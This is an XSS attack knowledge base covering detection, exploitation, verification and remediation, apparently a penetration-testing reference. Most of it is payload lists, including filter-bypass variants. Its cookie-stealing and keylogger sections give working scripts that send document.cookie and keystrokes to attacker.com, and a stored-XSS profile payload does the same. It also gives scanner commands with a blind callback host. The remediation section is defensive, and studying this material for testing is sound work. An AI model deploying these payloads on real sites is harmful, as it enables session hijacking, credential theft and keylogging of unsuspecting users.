# Cross-Site Scripting (XSS) Attack Knowledge Base

## Overview

Cross-Site Scripting (XSS) is a client-side code injection attack where an attacker injects malicious scripts into web pages viewed by other users. The malicious script executes in the victim's browser within the context of the vulnerable website, allowing cookie theft, session hijacking, defacement, and credential harvesting.

- **OWASP Classification**: A03:2021 - Injection
- **Common Targets**: Search fields, comment sections, user profile fields, URL parameters, HTTP headers reflected in pages
- **Severity**: Medium to High (CVSS 6.1-8.0)
- **Types**: Reflected XSS, Stored XSS, DOM-based XSS

## Detection Methods

### Manual Testing

1. **Basic probe**: Inject `<script>alert(1)</script>` and check if it executes
2. **HTML context**: Inject `"><img src=x onerror=alert(1)>` in input fields
3. **Attribute context**: Inject `" onfocus=alert(1) autofocus="` in attribute values
4. **JavaScript context**: Inject `';alert(1)//` in JS string values
5. **URL reflection**: Check if URL parameters are reflected without encoding

### Automated Detection

```bash
# Dalfox - fast XSS scanner
dalfox url "http://target.com/search?q=test" --blind "https://your-callback.xss.ht"

# Dalfox with parameter mining
dalfox url "http://target.com/page" --mining-dict

# XSStrike
python3 xsstrike.py -u "http://target.com/search?q=test"

# XSStrike - crawl mode
python3 xsstrike.py -u "http://target.com" --crawl

# kxss - find reflected parameters
echo "http://target.com/search?q=test&name=foo" | kxss

# Using nuclei with XSS templates
nuclei -u "http://target.com" -t xss/ -silent
```

### Judgment Criteria

- Injected HTML/JavaScript appears in page source without encoding
- Browser executes injected script (alert box, console output)
- User-controlled input reaches DOM sinks (innerHTML, document.write, eval)
- HTTP response lacks Content-Type or X-XSS-Protection headers

## Exploitation Techniques

### Basic Payloads

```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

### Context-Specific Payloads

```html
<!-- Inside HTML tag attribute -->
" onfocus=alert(1) autofocus="
" onmouseover=alert(1) "
' onfocus='alert(1)' autofocus='

<!-- Inside href/src attribute -->
javascript:alert(1)
data:text/html,<script>alert(1)</script>

<!-- Inside JavaScript string -->
';alert(1)//
";alert(1)//
</script><script>alert(1)</script>

<!-- Inside JavaScript template literal -->
${alert(1)}

<!-- Inside HTML comment -->
--><script>alert(1)</script><!--

<!-- Inside style attribute -->
expression(alert(1))  /* IE only */
```

### Stored XSS Payloads

```html
<!-- Profile name / comment fields -->
<img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">

<!-- Markdown injection -->
[clickme](javascript:alert(1))
![img](x"onerror="alert(1))

<!-- SVG-based -->
<svg><script>alert(document.domain)</script></svg>
```

### DOM-Based XSS Payloads

```javascript
// Common DOM sinks to look for:
// document.write(), innerHTML, outerHTML, eval(),
// setTimeout(), setInterval(), Function(),
// location.href, location.assign(), location.replace()

// URL fragment payloads (not sent to server)
http://target.com/page#<img src=x onerror=alert(1)>

// DOM clobbering
<form id=x><input name=y value=payload></form>
// Access via document.getElementById('x').y.value

// Prototype pollution leading to XSS
?__proto__[innerHTML]=<img src=x onerror=alert(1)>
```

### Filter Bypass Techniques

```html
<!-- Case variation -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x OnErRoR=alert(1)>

<!-- Encoding bypasses -->
<script>alert&#40;1&#41;</script>
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>

<!-- Double encoding -->
%253Cscript%253Ealert(1)%253C%252Fscript%253E

<!-- Without parentheses -->
<img src=x onerror=alert`1`>
<img src=x onerror="window['alert'](1)">
<img src=x onerror=throw`1`>

<!-- Without alert keyword -->
<img src=x onerror=confirm(1)>
<img src=x onerror=prompt(1)>
<img src=x onerror=[1].find(alert)>
<img src=x onerror=top['al'+'ert'](1)>

<!-- Without angle brackets -->
" onfocus=alert(1) autofocus="
' onfocus='alert(1)' autofocus='

<!-- Without quotes -->
<img src=x onerror=alert(1)>

<!-- Using SVG -->
<svg/onload=alert(1)>
<svg><animate onbegin=alert(1)>

<!-- Using math tags -->
<math><mi xlink:href="javascript:alert(1)">click</mi></math>

<!-- Null bytes -->
<scr%00ipt>alert(1)</scr%00ipt>

<!-- Newline/tab bypass -->
<img src=x onerror=a%0alert(1)>
<a href="javas%0acript:alert(1)">click</a>

<!-- Using constructor -->
<img src=x onerror="this.constructor.constructor('alert(1)')()">
```

### Cookie Stealing Payloads

```html
<!-- Fetch-based exfiltration -->
<script>fetch('https://attacker.com/?c='+document.cookie)</script>

<!-- Image-based exfiltration -->
<img src=x onerror="new Image().src='https://attacker.com/?c='+document.cookie">

<!-- XMLHttpRequest -->
<script>
var x=new XMLHttpRequest();
x.open('GET','https://attacker.com/?c='+document.cookie);
x.send();
</script>

<!-- Navigator.sendBeacon -->
<script>navigator.sendBeacon('https://attacker.com/',document.cookie)</script>
```

### Keylogger Payload

```html
<script>
document.onkeypress=function(e){
  fetch('https://attacker.com/?k='+e.key);
}
</script>
```

## Verification Methods

1. **Confirm execution**: Verify JavaScript executes in browser (use alert, console.log, or callback server)
2. **Check CSP**: Inspect Content-Security-Policy headers that may prevent exploitation
3. **Test across browsers**: Verify in Chrome, Firefox, Safari as behavior varies
4. **Stored XSS**: Confirm payload persists and fires for other users
5. **Evidence collection**:
   - HTTP request with payload
   - HTTP response showing unescaped payload
   - Screenshot of JavaScript execution
   - Browser console output

## Remediation Suggestions

### Quick Mitigations
- Implement Content-Security-Policy (CSP) header: `Content-Security-Policy: default-src 'self'; script-src 'self'`
- Set `X-Content-Type-Options: nosniff`
- Set `HttpOnly` and `Secure` flags on cookies
- Enable browser XSS filters: `X-XSS-Protection: 1; mode=block`

### Root Cause Fixes
- HTML-encode all output: `&lt;` `&gt;` `&amp;` `&quot;` `&#x27;`
- Use context-aware output encoding (HTML, JavaScript, URL, CSS)
- Use templating engines with auto-escaping enabled (Jinja2 autoescape, React JSX)
- Validate and sanitize all user input on the server side
- Use DOMPurify for client-side HTML sanitization
- Implement strict CSP with nonces or hashes
- Avoid dangerous DOM APIs (innerHTML, document.write, eval)
